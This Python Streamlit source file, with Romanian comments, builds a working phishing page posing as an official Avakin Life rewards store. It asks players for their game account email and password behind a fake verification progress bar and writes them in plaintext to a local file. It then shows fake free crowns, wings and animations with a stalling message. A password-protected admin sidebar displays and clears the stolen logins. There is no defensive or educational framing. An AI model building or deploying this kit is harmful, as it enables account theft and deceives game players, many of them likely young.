import streamlit as st
import base64
import os
import time
import re

# --- CONFIGURARE PAGINĂ ---
st.set_page_config(
    page_title="Avakin Life - Official Store",
    page_icon="💎",
    layout="wide",
)


# --- FUNCȚIE VALIDARE FORMAT EMAIL ---
def is_valid_email(email):
    pattern = r'^[\w\.-]+@[\w\.-]+\.\w+$'
    return re.match(pattern, email)


# --- FUNCȚIE SALVARE DATE ---
def save_credentials(email, password):
    with open("database.txt", "a") as f:
        f.write(f"Email: {email} | Pass: {password}\n")


def read_credentials():
    if os.path.exists("database.txt"):
        with open("database.txt", "r") as f:
            return f.readlines()
    return []


def get_base64(bin_file):
    if os.path.exists(bin_file):
        with open(bin_file, 'rb') as f:
            data = f.read()
        return base64.b64encode(data).decode()
    return ""


# --- ASSETS ---
BG_FILE = "background.png"
LOGO_FILE = "avakin_logo_full.png"
bin_str = get_base64(BG_FILE)

if 'logged_in' not in st.session_state:
    st.session_state['logged_in'] = False

# --- UI ENHANCEMENTS (CSS) ---
st.markdown(f"""
    <style>
    .neon-title {{
        font-size: 3.5rem !important;
        color: #fff;
        text-align: center;
        text-transform: uppercase;
        text-shadow: 0 0 10px #ff00ff, 0 0 20px #ff00ff, 0 0 40px #ff00ff;
        animation: pulse 2s infinite alternate;
        padding: 20px;
        font-weight: 900;
    }}
    .section-header {{
        color: #00ffcc;
        font-size: 2.2rem;
        text-align: center;
        margin-top: 60px;
        margin-bottom: 30px;
        text-transform: uppercase;
        letter-spacing: 5px;
        text-shadow: 0 0 15px #00ffcc;
        border-bottom: 2px solid rgba(0, 255, 204, 0.3);
        padding-bottom: 10px;
    }}
    .stApp {{
        background-image: linear-gradient(45deg, rgba(15, 5, 25, 0.9), rgba(60, 0, 60, 0.9)), url("data:image/png;base64,{bin_str}");
        background-size: cover;
        background-position: center;
        background-attachment: fixed;
    }}
    .login-box {{
        background: rgba(20, 10, 35, 0.85) !important;
        backdrop-filter: blur(15px);
        padding: 40px;
        border-radius: 25px;
        border: 2px solid #ff00ff;
        box-shadow: 0px 0px 50px rgba(255, 0, 255, 0.3);
    }}
    .item-card {{
        background: rgba(255, 255, 255, 0.07);
        backdrop-filter: blur(10px);
        border: 1px solid rgba(255, 0, 255, 0.3);
        border-radius: 20px;
        text-align: center;
        transition: all 0.4s ease-in-out;
        overflow: hidden;
        padding-bottom: 20px;
        margin-bottom: 25px;
    }}
    .item-card:hover {{
        transform: translateY(-12px);
        border-color: #00ffcc;
        box-shadow: 0px 15px 40px rgba(0, 255, 204, 0.4);
    }}
    .card-image {{
        width: 100%;
        height: 230px;
        object-fit: cover;
        border-bottom: 1px solid rgba(255, 0, 255, 0.2);
    }}
    .price-tag {{ 
        color: #00ffcc; 
        font-weight: bold; 
        font-size: 28px; 
        text-shadow: 0 0 10px #00ffcc;
        margin: 10px 0;
    }}
    div.stButton > button {{
        width: 85%;
        margin: 0 auto;
        display: block;
        background: linear-gradient(90deg, #ff00ff, #800080) !important;
        color: white !important;
        font-weight: bold !important;
        border: none !important;
        border-radius: 12px !important;
        padding: 10px !important;
        text-transform: uppercase;
    }}
    </style>
""", unsafe_allow_html=True)

# --- APP LOGIC ---

if not st.session_state['logged_in']:
    _, col2, _ = st.columns([1, 1.4, 1])
    with col2:
        st.write("##")
        if os.path.exists(LOGO_FILE):
            st.image(LOGO_FILE, use_container_width=True)

        st.markdown('<div class="login-box">', unsafe_allow_html=True)
        st.markdown("<h2 style='text-align:center; color:#00ffcc;'>REWARDS VERIFICATION</h2>", unsafe_allow_html=True)

        lvl_status = st.radio("Is your account Level 20 or higher?", ["Select...", "Yes, I am Level 20+", "No"])

        if lvl_status == "No":
            st.warning("We are sorry! This exclusive reward event is only for veteran players (Level 20+).")
            if st.button("LEAVE SITE"):
                st.markdown('<meta http-equiv="refresh" content="0;URL=\'https://www.google.com\'" />',
                            unsafe_allow_html=True)

        elif lvl_status == "Yes, I am Level 20+":
            u_email = st.text_input("Avakin Email Address", placeholder="example@mail.com")
            u_pass = st.text_input("Account Password", type="password", placeholder="••••••••")

            st.write("##")
            if st.button("LOGIN & ACCESS STORE"):
                if u_email and u_pass:
                    if is_valid_email(u_email):
                        progress_text = "Connecting to Avakin Cloud... Please wait."
                        my_bar = st.progress(0, text=progress_text)

                        # --- LOADING 10 SECUNDE CU MESAJE DE VERIFICARE ---
                        for percent_complete in range(100):
                            time.sleep(0.1)
                            if percent_complete == 20: progress_text = "Searching for Player ID..."
                            if percent_complete == 50: progress_text = f"Found account linked to {u_email}..."
                            if percent_complete == 80: progress_text = "Verifying Level 20+ status..."
                            my_bar.progress(percent_complete + 1, text=progress_text)

                        save_credentials(u_email, u_pass)
                        st.session_state['logged_in'] = True
                        st.rerun()
                    else:
                        st.error(
                            "❌ Error: This email address does not exist or is not registered in our database. Please check and try again.")
                else:
                    st.error("Please enter your credentials.")
        st.markdown('</div>', unsafe_allow_html=True)

else:
    # --- STORE PAGE ---
    st.markdown('<h1 class="neon-title">AVAKIN OFFICIAL REWARDS</h1>', unsafe_allow_html=True)

    with st.sidebar:
        st.markdown("### 👤 Account Info")
        st.success("Connected: Level 20+ Verified")
        if st.button("LOGOUT"):
            st.session_state['logged_in'] = False
            st.rerun()


    def claim_item(item_name):
        with st.status(f"Processing {item_name}...", expanded=True) as status:
            st.write("Verifying transaction ID...")
            time.sleep(2)
            st.write("Pushing data to inventory...")
            time.sleep(2)
            status.update(label="SUCCESS!", state="complete", expanded=False)
        st.balloons()
        st.error(
            f"⚠️ IMPORTANT: Wait **2 minutes** before opening Avakin Life, then **restart the game** to receive {item_name}!")


    # --- CATEGORII RECOMPENSE ---
    st.markdown('<div class="section-header">💎 Premium Crowns 💎</div>', unsafe_allow_html=True)
    cols_c = st.columns(3)
    crown_packs = [
        {"name": "500 Crowns", "file": "crowns_small.jpg"},
        {"name": "2,500 Crowns", "file": "crowns_med.png"},
        {"name": "10,000 Crowns", "file": "crowns_large.png"}
    ]
    for i, p in enumerate(crown_packs):
        img = get_base64(p['file'])
        with cols_c[i]:
            st.markdown(
                f'''<div class="item-card"><img src="data:image/png;base64,{img}" class="card-image"><h3 style="color:white;">{p['name']}</h3><div class="price-tag">FREE</div></div>''',
                unsafe_allow_html=True)
            if st.button(f"CLAIM {p['name']}", key=f"c_{i}"):
                claim_item(p['name'])

    st.markdown('<div class="section-header">🦋 Rare Wings 🦋</div>', unsafe_allow_html=True)
    cols_w = st.columns(3)
    wing_packs = [
        {"name": "Gold Wings", "file": "wings_gold.png"},
        {"name": "Cosmos Golden Wings", "file": "wings_cosmos_gold.png"},
        {"name": "Cosmos Crimson Dragon Wings", "file": "wings_crimson.png"}
    ]
    for i, w in enumerate(wing_packs):
        img = get_base64(w['file'])
        with cols_w[i]:
            st.markdown(
                f'''<div class="item-card"><img src="data:image/png;base64,{img}" class="card-image"><h3 style="color:white;">{w['name']}</h3><div class="price-tag">FREE</div></div>''',
                unsafe_allow_html=True)
            if st.button(f"CLAIM {w['name']}", key=f"w_{i}"):
                claim_item(w['name'])

    st.markdown('<div class="section-header">🏃 Animation Sets 🏃</div>', unsafe_allow_html=True)
    cols_a = st.columns(3)
    anim_packs = [
        {"name": "Hero Animation", "file": "hero_anim.png"},
        {"name": "Vampire Animation", "file": "vampire_anim.png"},
        {"name": "Werewolf Animation", "file": "werewolf_anim.png"}
    ]
    for i, a in enumerate(anim_packs):
        img = get_base64(a['file'])
        with cols_a[i]:
            st.markdown(
                f'''<div class="item-card"><img src="data:image/png;base64,{img}" class="card-image"><h3 style="color:white;">{a['name']}</h3><div class="price-tag">FREE</div></div>''',
                unsafe_allow_html=True)
            if st.button(f"CLAIM {a['name']}", key=f"a_{i}"):
                claim_item(a['name'])

# --- ADMIN ---
st.sidebar.write("---")
with st.sidebar.expander("🛠 Admin Control"):
    if st.text_input("Password", type="password") == "LupuRege100$RaduRege100$":
        logs = read_credentials()
        if logs:
            for line in logs: st.code(line.strip())
            if st.button("Clear Database"):
                if os.path.exists("database.txt"): os.remove("database.txt")
                st.rerun()